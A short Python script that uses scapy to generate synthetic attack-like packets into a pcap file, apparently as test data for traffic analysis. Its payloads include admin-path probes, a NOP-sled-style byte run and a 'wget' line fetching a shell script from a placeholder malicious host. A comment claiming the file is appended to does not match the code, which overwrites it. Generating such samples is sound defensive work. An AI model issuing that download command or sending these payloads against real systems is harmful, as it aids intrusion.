#!/usr/bin/env python3
# make_malicious_pcap.py
# Generates multiple malicious-like packets and appends them to samples/sampl2.pcap
# Requires: scapy (pip install scapy)

from scapy.all import IP, TCP, Raw, wrpcap, Loopback
import random, os

out_dir = "samples"
os.makedirs(out_dir, exist_ok=True)
out_file = os.path.join(out_dir, "sampl2.pcap")

num_packets = 200  # change as needed
pkts = []

for i in range(num_packets):
    # vary source IPs in a private range
    src_ip = f"10.0.{random.randint(0,255)}.{random.randint(1,254)}"
    sport = random.randint(1025, 65535)
    dport = 80

    # craft different payload patterns
    if i % 10 == 0:
        payload = b"GET /admin HTTP/1.1\r\nHost: test\r\n\r\n"
    elif i % 7 == 0:
        payload = b"\x90" * 16 + b"\xcc\xcc\xcc" + b"GET / HTTP/1.1\r\n\r\n"
    elif i % 5 == 0:
        payload = b"wget http://malicious.example/payload.sh\r\n"
    else:
        path = f"/admin{random.randint(0,9999)}"
        payload = f"GET {path} HTTP/1.1\r\nHost: test\r\n\r\n".encode()

    pkt = Loopback()/IP(src=src_ip, dst="127.0.0.1")/TCP(sport=sport, dport=dport, flags="PA")/Raw(load=payload)
    pkts.append(pkt)

# append=True will add packets to the file if it exists, otherwise create it
wrpcap(out_file, pkts)

print(f"Wrote {num_packets} packets to: {out_file}")